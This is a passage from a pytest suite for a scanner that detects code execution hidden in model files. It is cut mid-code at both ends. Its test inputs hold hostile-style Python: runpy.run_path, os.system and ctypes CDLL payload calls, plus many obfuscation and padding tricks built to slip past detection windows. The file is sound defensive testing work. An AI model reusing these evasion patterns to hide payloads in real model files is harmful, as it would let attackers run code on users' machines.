            (b"import runpy\n(run,) = (runpy.run_path,)\n", b"run('payload.py')"),
            (b"from runpy import run_path\nrun = run_path\n", b"run('payload.py')"),
            (b'marker = \'"""\'\nimport runpy as rp\n', b"rp.run_path('payload.py')"),
            (b'text = """\n# closes """\nimport runpy as rp\n', b"rp.run_path('payload.py')"),
        ],
    )
    def test_scan_model_detects_runpy_with_prefix_across_gap(
        self, window_padding: bytes, prefix: bytes, expression: bytes
    ) -> None:
        tail = b"def payload():\n    return " + expression + b"\n"
        source = b"\x00\xff" + prefix + window_padding * 2 + tail

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_reports_tail_runpy_when_omitted_middle_may_restore_overwrite(
        self, window_padding: bytes
    ) -> None:
        source = (
            b"\x00\xffimport runpy\n"
            b"runpy.run_path = len\n"
            + window_padding
            + b"runpy.__dict__['run_path'] = runpy.run_module\n"
            + window_padding
            + b"def payload():\n    return runpy.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_reports_tail_runpy_when_safe_middle_state_is_omitted(self, window_padding: bytes) -> None:
        source = (
            b"\x00\xffimport runpy\n"
            + window_padding
            + b"runpy.run_path = len\n"
            + window_padding
            + b"def payload():\n    return runpy.run_path([])\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_deep_priority_import_in_function_context(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding(b"    # pad\n")
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"def payload():\n"
            + padding
            + b"    import runpy as rp\n"
            + b"    return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_priority_alias_call_after_import_window(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = b"\x00\xff" + leading_blocks + b"import runpy as rp\n" + padding + b"rp.run_path('payload.py')\n"

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_does_not_report_safe_late_priority_overwrite_from_compact_span(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding(b"    # pad\n")
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"def payload():\n"
            + padding
            + b"    import runpy\n"
            + b"    runpy.run_path = len\n"
            + b"    return runpy.run_path([])\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_ignores_late_priority_alias_use_inside_multiline_string(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding(b"    # pad\n")
        source = (
            b"\x00\xff" + leading_blocks + b"def payload():\n"
            b"    import runpy as rp\n" + padding + b'    text = """\n'
            b"    rp.run_path('payload.py')\n"
            b'    """\n'
            b"    return 1\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_detects_late_rebound_alias_call_after_priority_window(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff" + leading_blocks + b"import runpy as rp\n" + padding + b"rp.run_path = runpy.run_module\n"
            b"rp.run_path('payload')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_preserves_raw_runpy_call_between_compact_priority_segments(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding_before = _priority_snippet_padding(b"# before\n")
        padding_after = _priority_snippet_padding(b"# after\n")
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import os\n"
            + padding_before
            + b"runpy.run_path('payload.py')\n"
            + padding_after
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_alias_call_after_non_call_alias_use(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy as rp\n"
            + padding
            + b"rp.other = 1\nrp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_assignment_alias_call_after_priority_window(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff" + leading_blocks + b"import runpy\nrun = runpy.run_path\n" + padding + b"run('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_shadowed_late_assignment_alias_call_after_priority_window(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy\nrun = runpy.run_path\n"
            + padding
            + b"run = len\n"
            + padding
            + b"run([])\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize(
        "shadow_block",
        [
            b"del c\n",
            b"(c := len)\n",
            b"for c in [len]:\n    pass\n",
            b"with contextlib.suppress(Exception) as c:\n    pass\n",
        ],
    )
    def test_scan_model_honors_late_ctypes_alias_shadowing_after_priority_window(self, shadow_block: bytes) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import ctypes as c\nimport contextlib\n"
            + padding
            + shadow_block
            + padding
            + b"c.CDLL('libpayload.so')\n"
        )

        assert "Native library loading detected" not in _execution_patterns(source)

    def test_scan_model_ignores_dead_branch_priority_import_after_default_cap(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"if False:\n    import runpy as rp\n"
            + padding
            + b"rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_priority_import_offsets_ignore_non_executable_import_text(self) -> None:
        source = (
            b'value = "import os"\n'
            b"value = '\xc3\xa9 import os'\n"
            b"# import runpy\n"
            b'text = """\nimport subprocess\n"""\n'
            b"if True:\n    import ctypes as c\n"
            b"value = 1; import webbrowser as browser\n"
            b"if True: from webbrowser import open as inline_open; inline_open('safe')\n"
            b"label: from webbrowser import open as invalid_open\n"
            b"value if flag else label: from webbrowser import open as ternary_open\n"
            b"value = 'if True: from webbrowser import open as quoted_open'\n"
            b"# if True: from webbrowser import open as commented_open\n"
            b"\x00\xffimport os as alias\n"
        )

        offsets = jit_script_module._priority_import_offsets(source)

        assert offsets == [
            source.index(b"import ctypes"),
            source.index(b"import webbrowser"),
            source.index(b"from webbrowser import open as inline_open"),
            source.index(b"import os as alias"),
        ]

    def test_scan_model_ignores_non_ascii_string_priority_decoys(self) -> None:
        import_decoys = b"value = '\xc3\xa9 import os'\n" * (
            jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPETS + 2
        )
        source = b"\x00\xff" + import_decoys + b"import os as alias\nalias.system('payload')\n"

        assert "OS command execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_priority_import_decoys_before_late_dangerous_import(self) -> None:
        import_decoys = b"# import os\n" * (jit_script_module._MAX_PRIORITY_EMBEDDED_PYTHON_SNIPPETS + 2)
        source = b"\x00\xff" + import_decoys + b"import os as alias\nalias.system('payload')\n"

        assert "OS command execution detected" in _execution_patterns(source)

    def test_scan_model_keeps_late_semicolon_priority_import(self, excess_source_starts: bytes) -> None:
        source = b"\x00\xff" + excess_source_starts + b"value = 1; import os as alias\nalias.system('payload')\n"

        assert "OS command execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "body",
        [
            b"opener('https://example.invalid')",
            b"alias = opener; alias('https://example.invalid')",
            b"(alias := opener)('https://example.invalid')",
        ],
    )
    @pytest.mark.parametrize(("condition", "should_detect"), [(b"True", True), (b"False", False)])
    def test_scan_model_keeps_late_one_line_compound_priority_import(
        self,
        condition: bytes,
        should_detect: bool,
        body: bytes,
        excess_source_starts: bytes,
    ) -> None:
        detector = JITScriptDetector()
        source = (
            b"\x00\xff"
            + excess_source_starts
            + b"if "
            + condition
            + b": from webbrowser import open as opener; "
            + body
            + b"\n"
        )

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert (
            any(
                finding.type == "code_execution_pattern" and finding.pattern == "Web browser launch detected"
                for finding in findings
            )
            is should_detect
        )

    @pytest.mark.parametrize("clause", [b"else:", b"elif flag:", b"except Exception:", b"finally:"])
    def test_scan_model_keeps_priority_import_after_standalone_continuation_header(
        self, clause: bytes, excess_source_starts: bytes
    ) -> None:
        source = (
            b"\x00\xff"
            + excess_source_starts
            + clause
            + b" from webbrowser import open as opener; opener('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source)

    def test_scan_model_probes_import_after_detached_continuation_header(self) -> None:
        source = (
            b"\x00\xffif True:\n"
            b"    pass\n"
            b"marker = 1\n"
            b"else: from webbrowser import open as opener; opener('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source)

    def test_scan_model_probes_import_after_duplicate_else_header(self) -> None:
        source = (
            b"\x00\xffif True:\n"
            b"    pass\n"
            b"else:\n"
            b"    pass\n"
            b"else: from webbrowser import open as opener; opener('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source)

    @pytest.mark.parametrize(("condition", "should_detect"), [(b"True", False), (b"False", True)])
    def test_scan_model_preserves_context_for_same_line_continuation_import(
        self,
        condition: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            b"\x00\xffif "
            + condition
            + b":\n    pass\nelse: from webbrowser import open as opener; opener('https://example.invalid')\n"
        )

        assert ("Web browser launch detected" in _execution_patterns(source)) is should_detect

    def test_scan_model_detects_indented_priority_import_after_default_cap(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = (
            b"\x00\xff" + leading_blocks + b"if True:\n" + b"    import runpy\n" + b"    runpy.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "compound_payload",
        [
            b"if flag:\n    pass\nelse:\n    import runpy\n    runpy.run_path('payload.py')\n",
            b"try:\n    pass\nexcept Exception:\n    import runpy\n    runpy.run_path('payload.py')\n",
            b"try:\n    pass\nfinally:\n    import runpy\n    runpy.run_path('payload.py')\n",
        ],
    )
    def test_scan_model_detects_clause_priority_import_after_default_cap(self, compound_payload: bytes) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = b"\x00\xff" + leading_blocks + compound_payload

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_alias_comparisons_before_late_priority_attribute_load(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        comparisons = b"".join(b"c == None\n" for _index in range(_PRIORITY_USAGE_STRESS_LINES))
        source = b"\x00\xff" + leading_blocks + b"import ctypes as c\n" + padding + comparisons + b"c.cdll.msvcrt\n"

        assert "Native library loading detected" in _execution_patterns(source)

    @pytest.mark.parametrize("filler_line", [b"foo(c=1)\n", b"obj.c = 1\n"])
    def test_scan_model_ignores_nonbinding_alias_syntax_before_late_priority_attribute_load(
        self, filler_line: bytes
    ) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        filler = filler_line * _PRIORITY_USAGE_STRESS_LINES
        source = b"\x00\xff" + leading_blocks + b"import ctypes as c\n" + padding + filler + b"c.cdll.msvcrt\n"

        assert "Native library loading detected" in _execution_patterns(source)

    def test_scan_model_bounds_shadow_only_priority_lines_before_late_call(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        shadows = b"c = len\n" * _PRIORITY_USAGE_STRESS_LINES
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import ctypes as c\n"
            + padding
            + shadows
            + b"import ctypes as c\n"
            + b"c.cdll.msvcrt\n"
        )

        assert "Native library loading detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "shadow_line",
        [
            b"run, other = len, 1\n",
            b"(run) = len\n",
            b"[run] = [len]\n",
            b"other, (run, final) = 1, (len, 2)\n",
            b"*run, other = [len], 1\n",
        ],
    )
    def test_scan_model_honors_destructured_alias_shadowing_before_late_priority_call(self, shadow_line: bytes) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy\nrun = runpy.run_path\n"
            + padding
            + shadow_line
            + padding
            + b"run([])\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize(
        "shadow_import",
        [
            b"import math as run\n",
            b"from math import sqrt as run\n",
        ],
    )
    def test_scan_model_honors_import_alias_shadowing_before_late_priority_call(self, shadow_import: bytes) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy\nrun = runpy.run_path\n"
            + padding
            + shadow_import
            + padding
            + b"run(1)\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_keeps_scanning_after_shadow_only_priority_lines(self, detector: JITScriptDetector) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        shadows = b"c = len\n" * 512
        shadow_candidate = shadows + b"import ctypes as c\nc.cdll.msvcrt\n"
        usage_lines, proved_rule_codes = jit_script_module._priority_alias_usage_lines(
            shadow_candidate,
            frozenset({b"c"}),
            0,
        )
        source = b"\x00\xff" + leading_blocks + b"import ctypes as c\n" + padding + shadow_candidate

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert usage_lines == []
        assert proved_rule_codes == frozenset()
        assert any(
            f.type == "code_execution_pattern" and f.pattern == "Native library loading detected" for f in findings
        )

    @pytest.mark.parametrize(
        "clause_source",
        [
            (b"def payload(flag):\n    if flag:\n        return None\n    else:\n        # pad\n"),
            (b"def payload():\n    try:\n        return None\n    except Exception:\n        # pad\n"),
            (b"def payload():\n    try:\n        value = 1\n    finally:\n        # pad\n"),
        ],
    )
    def test_scan_model_detects_deep_priority_import_inside_compound_clauses(self, clause_source: bytes) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding(b"        # pad\n")
        source = (
            b"\x00\xff"
            + leading_blocks
            + clause_source
            + padding
            + b"        import runpy as rp\n"
            + b"        return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_preserves_multiple_shadowed_aliases_before_late_safe_call(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy\n"
            + b"a = runpy.run_path\n"
            + b"b = runpy.run_module\n"
            + b"c = runpy._run_module_as_main\n"
            + padding
            + b"a = len\n"
            + b"b = len\n"
            + b"c = len\n"
            + b"a([])\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_detects_live_alias_call_on_shadow_line(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy\n"
            + b"a = runpy.run_path\n"
            + b"b = runpy.run_module\n"
            + padding
            + b"a = len; b('payload')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_keeps_scanning_after_same_line_safe_shadow_call(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy\n"
            + b"a = runpy.run_path\n"
            + b"b = runpy.run_module\n"
            + padding
            + b"a = len; a([])\n"
            + padding
            + b"b('payload')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_safe_same_line_shadow_calls_do_not_exhaust_priority_budget(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        safe_shadow_calls = b"".join(b"a = len; a([])\n" + padding for _index in range(_PRIORITY_USAGE_STRESS_LINES))
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy\n"
            + b"a = runpy.run_path\n"
            + b"b = runpy.run_module\n"
            + padding
            + safe_shadow_calls
            + b"b('payload')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_indented_safe_same_line_shadow_calls_do_not_exhaust_priority_budget(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding(b"    # pad\n")
        safe_shadow_calls = b"".join(
            b"    a = len; a([])\n" + padding for _index in range(_PRIORITY_USAGE_STRESS_LINES)
        )
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"def payload():\n"
            + b"    import runpy\n"
            + b"    a = runpy.run_path\n"
            + b"    b = runpy.run_module\n"
            + padding
            + safe_shadow_calls
            + b"    return b('payload')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_same_line_call_before_shadow(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy\n"
            + b"a = runpy.run_path\n"
            + padding
            + b"a('payload.py'); a = len\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_same_line_alias_capture_before_shadow(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy as a\n"
            + padding
            + b"b = a.run_path; a = len\n"
            + padding
            + b"b('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_unrelated_assignment_alias_before_delayed_priority_call(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xff"
            + leading_blocks
            + b"import runpy as rp\nx = 1\n"
            + padding
            + b"x()\n"
            + padding
            + b"rp.run_path('payload.py')\n"
            + padding
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_function_local_assignment_alias_after_priority_window(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding(b"    # pad\n")
        source = (
            b"\x00\xff" + leading_blocks + b"def payload():\n"
            b"    import runpy\n"
            b"    run = runpy.run_path\n" + padding + b"    return run('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "call_line",
        [
            b"getattr(rp, 'run_path')('payload.py')\n",
            b"getattr(\n    rp, 'run_' + 'path'\n)('payload.py')\n",
        ],
    )
    def test_scan_model_detects_late_getattr_priority_alias_call(self, call_line: bytes) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(b"\x00\xff" + leading_blocks + b"import runpy as rp\n", call_line)

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("import_line", "call_line"),
        [
            (b"from runpy import run_path as runner\n", b"(runner)('payload.py')\n"),
            (b"from runpy import run_path as runner\n", b"(\n runner\n)('payload.py')\n"),
            (b"from runpy import run_path as runner\n", b"(\n runner\n) \\\n('payload.py')\n"),
            (b"from runpy import run_path as runner\n", b"runner \\\n('payload.py')\n"),
            (b"import runpy as rp\n", b"((rp).run_path)('payload.py')\n"),
            (b"import runpy as rp\n", b"(\n rp.run_path\n)('payload.py')\n"),
            (b"import runpy as rp\n", b"(\n rp.run_path\n) \\\n('payload.py')\n"),
            (b"import runpy as rp\n", b"rp.run_path \\\n('payload.py')\n"),
            (b"import runpy as rp\n", b"rp \\\n    .run_path('payload.py')\n"),
        ],
    )
    def test_scan_model_detects_late_parenthesized_priority_alias_call(
        self, import_line: bytes, call_line: bytes
    ) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(b"\x00\xff" + leading_blocks + import_line, call_line)

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("late_bindings", "call_line"),
        [
            (b"runner = rp.run_path\n", b"runner('payload.py')\n"),
            (b"runner = rp.run_path\n", b"(runner)('payload.py')\n"),
            (b"runner = rp.run_path\n", b"(\n runner\n)('payload.py')\n"),
            (b"runner = rp.run_path\n", b"runner \\\n('payload.py')\n"),
            (b"first = rp.run_path\nrunner = first\n", b"(runner)('payload.py')\n"),
            (b"enabled = True\nrunner = rp.run_path if enabled else print\n", b"(runner)('payload.py')\n"),
            (b"runner = rp.run_path or print\n", b"(runner)('payload.py')\n"),
            (b"runner = False or rp.run_path\n", b"(runner)('payload.py')\n"),
            (
                b"enabled = True\nrunner = (\n    rp.run_path\n    if enabled\n    else print\n)\n",
                b"(runner)('payload.py')\n",
            ),
            (b"mod = rp\n", b"getattr(mod, 'run_path')('payload.py')\n"),
            (b"\x00\xffmod = rp\n", b"getattr(mod, 'run_path')('payload.py')\n"),
        ],
    )
    def test_scan_model_detects_late_derived_priority_alias_call(self, late_bindings: bytes, call_line: bytes) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(b"\x00\xff" + leading_blocks + b"import runpy as rp\n", late_bindings + call_line)

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_long_late_derived_alias_chain_with_bounded_replay(self) -> None:
        bindings = b"value_0 = rp.run_path\n" + b"".join(
            f"value_{index} = value_{index - 1}\n".encode() for index in range(1, 40_000)
        )
        source = _padded_source(b"\x00\xffimport runpy as rp\n", bindings + b"(value_39999)('payload.py')\n")

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("priority_import", "call_line", "expected_pattern"),
        [
            (b"import runpy as rp\n", b"rp.run_path.__call__('payload.py')\n", "Dynamic module execution detected"),
            _webbrowser_alias_case(
                b"wb.open.__call__('https://example.invalid')\n",
            ),
            _ctypes_alias_case(b"c.CDLL.__call__('payload.so')\n"),
            (
                b"import runpy as rp\n",
                b"(rp.run_path).__call__('payload.py')\n",
                "Dynamic module execution detected",
            ),
            _webbrowser_alias_case(
                b"(wb.open).__call__('https://example.invalid')\n",
            ),
            _ctypes_alias_case(b"(c.CDLL).__call__('payload.so')\n"),
            (
                b"import runpy as rp\n",
                b"(\n rp.run_path\n).__call__('payload.py')\n",
                "Dynamic module execution detected",
            ),
            _webbrowser_alias_case(
                b"(\n wb.open\n).__call__('https://example.invalid')\n",
            ),
            _ctypes_alias_case(
                b"(\n c.CDLL\n).__call__('payload.so')\n",
            ),
            (
                b"import runpy as rp\n",
                b"rp.run_path.__call__(\n    'payload.py'\n)\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\n",
                b"(\n    rp.run_path\n) \\\n.__call__('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\n",
                b"rp.run_path.\\\n__call__('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\n",
                b"(\n    rp.run_path  # callable\n    .__call__('payload.py')\n)\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\n",
                b"(\n    rp.run_path.__call__  # invoke\n    ('payload.py')\n)\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\n",
                b"(\n    (rp.run_path)  # callable\n    .__call__('payload.py')\n)\n",
                "Dynamic module execution detected",
            ),
            (
                b"from runpy import run_path as runner\n",
                b"runner.__call__.__call__(\n    'payload.py'\n)\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\n",
                b"getattr(rp.run_path, '__call__')('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\n",
                b"getattr(\n    rp.run_path,\n    '__call__'\n)(\n    'payload.py'\n)\n",
                "Dynamic module execution detected",
            ),
            _ctypes_alias_case(
                b"getattr(c, 'CDLL').__call__('payload.so')\n",
            ),
            _ctypes_alias_case(
                b"vars(c)['CDLL'].__call__('payload.so')\n",
            ),
            _ctypes_alias_case(
                b"object.__getattribute__(c, 'CDLL')('payload.so')\n",
            ),
            _ctypes_alias_case(
                b"type(c).__getattribute__(c, 'CDLL')('payload.so')\n",
            ),
            _ctypes_alias_case(
                b"vars(c).get('CDLL')('payload.so')\n",
            ),
            _ctypes_alias_case(
                b"dict.get(vars(c), 'CDLL')('payload.so')\n",
            ),
        ],
    )
    def test_scan_model_detects_long_explicit_dunder_call_with_bounded_replay(
        self, priority_import: bytes, call_line: bytes, expected_pattern: str
    ) -> None:
        source = _padded_source(b"\x00\xff" + priority_import, call_line)

        assert expected_pattern in _execution_patterns(source)

    def test_scan_model_ignores_long_passive_reference_chain_with_bounded_replay(
        self, detector: JITScriptDetector, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        padding = _priority_snippet_padding()
        bindings = b"value_0 = print(rp.run_path)\n" + b"".join(
            f"value_{index} = value_{index - 1}\n".encode() for index in range(1, 40_000)
        )
        source = b"\x00\xffimport runpy as rp\n" + padding + bindings + b"(value_39999)('safe')\n" + padding

        original_extraction_windows = jit_script_module._embedded_python_extraction_windows

        def assert_unique_extraction_windows(data: bytes) -> list[tuple[bytes, bool]]:
            windows = original_extraction_windows(data)
            assert len(windows) == len(set(windows))
            return windows

        def reject_heavy_replay(*_args: object, **_kwargs: object) -> bool:
            raise AssertionError("proven passive forwarding must not enter heavyweight replay")

        monkeypatch.setattr(jit_script_module, "_embedded_python_extraction_windows", assert_unique_extraction_windows)
        monkeypatch.setattr(jit_script_module, "_late_assignment_binds_builtins_mapping", reject_heavy_replay)

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert not any(
            f.type == "code_execution_pattern" and f.pattern == "Dynamic module execution detected" for f in findings
        )
        incomplete_reasons = {
            finding.details.get("reason") for finding in findings if finding.type == "analysis_incomplete"
        }
        assert {
            jit_script_module._EMBEDDED_PYTHON_BYTE_LIMIT_REASON,
            jit_script_module._EMBEDDED_PYTHON_SNIPPET_LIMIT_REASON,
        } <= incomplete_reasons

    @pytest.mark.parametrize(
        "binding",
        [
            b"print = rp.run_path\nvalue_0 = print(rp.run_path)\n",
            b"value_0 = print(rp.run_path('payload.py'))\n",
        ],
    )
    def test_scan_model_does_not_treat_executing_print_shapes_as_passive(self, binding: bytes) -> None:
        forwards = b"".join(f"value_{index} = value_{index - 1}\n".encode() for index in range(1, 64))
        source = b"\x00\xffimport runpy as rp\n" + binding + forwards + b"value_63('safe')\n"

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_forwarded_conditional_alias_beyond_replay_budget(self) -> None:
        bindings = b"enabled = True\nvalue_0 = rp.run_path if enabled else print\n" + b"".join(
            f"value_{index} = value_{index - 1}\n".encode() for index in range(1, 2_000)
        )
        source = _padded_source(b"\x00\xffimport runpy as rp\n", bindings + b"(value_1999)('payload.py')\n")

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_conditional_expression_alias_call(self) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\n", b"(rp.run_path if True else print)('payload.py')\n")

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_ignores_late_statically_safe_conditional_expression_alias_call(self) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\n", b"(rp.run_path if False else print)('safe')\n")

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_detects_late_member_load_invoked_by_local_target(self) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\n", b"for f in [rp.run_path]: f('payload.py')\n")

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_compound_alias_call(self) -> None:
        source = _padded_source(
            b"\x00\xffimport runpy as rp\n", b"try:\n    pass\nfinally:\n    rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_same_line_assignment_alias_call(self) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\n", b"x = 0; rp.run_path('payload.py')\n")

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_vars_alias_lookup_call(self) -> None:
        source = _padded_source(b"\x00\xffimport ctypes as c\n", b"vars(c)['CDLL']('payload')\n")

        assert "Native library loading detected" in _execution_patterns(source)

    def test_scan_model_ignores_long_chain_after_safe_module_rebind(self) -> None:
        bindings = b"rp = object()\nvalue_0 = rp.run_path\n" + b"".join(
            f"value_{index} = value_{index - 1}\n".encode() for index in range(1, 2_000)
        )
        source = _padded_source(b"\x00\xffimport runpy as rp\n", bindings + b"(value_1999)('safe')\n")

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_detects_long_parenthesized_forwarding_chain_with_bounded_replay(self) -> None:
        # Every link must preserve the alias for the final call to be dangerous.
        suffixes = (
            b"",
            b"  # inert",
            b";",
            b"; pass",
            b"; None",
            b"; ...",
            b"; ()",
            b"; []",
            b"; {}",
            b"; not None",
            b"; b''",
            b"; r''",
            b"; 1j",
            b"; 1e3",
            b"; 1_000",
            b"; 0x10",
            b"; 0b1",
            b"; b''; [1]",
            b"  # ; b''",
            b"  # ; 0x10",
            b"  # ; []",
        )
        bindings = b"value_0 = rp.run_path\n" + b"".join(
            f"value_{index} = (value_{index - 1})".encode() + suffixes[index % len(suffixes)] + b"\n"
            for index in range(1, 40_000)
        )
        source = _padded_source(b"\x00\xffimport runpy as rp\n", bindings + b"(value_39999)('payload.py')\n")

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_long_varying_literal_forwarding_suffixes_with_bounded_replay(self) -> None:
        bindings = b"value_0 = rp.run_path\n" + b"".join(
            f"value_{index} = (value_{index - 1}); [{index}]\n".encode() for index in range(1, 10_000)
        )
        source = _padded_source(b"\x00\xffimport runpy as rp\n", bindings + b"(value_9999)('payload.py')\n")

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_deep_nested_inert_forwarding_suffix_without_recursion(self) -> None:
        nested_literal = b"[" * 1_200 + b"0" + b"]" * 1_200
        source = _padded_source(
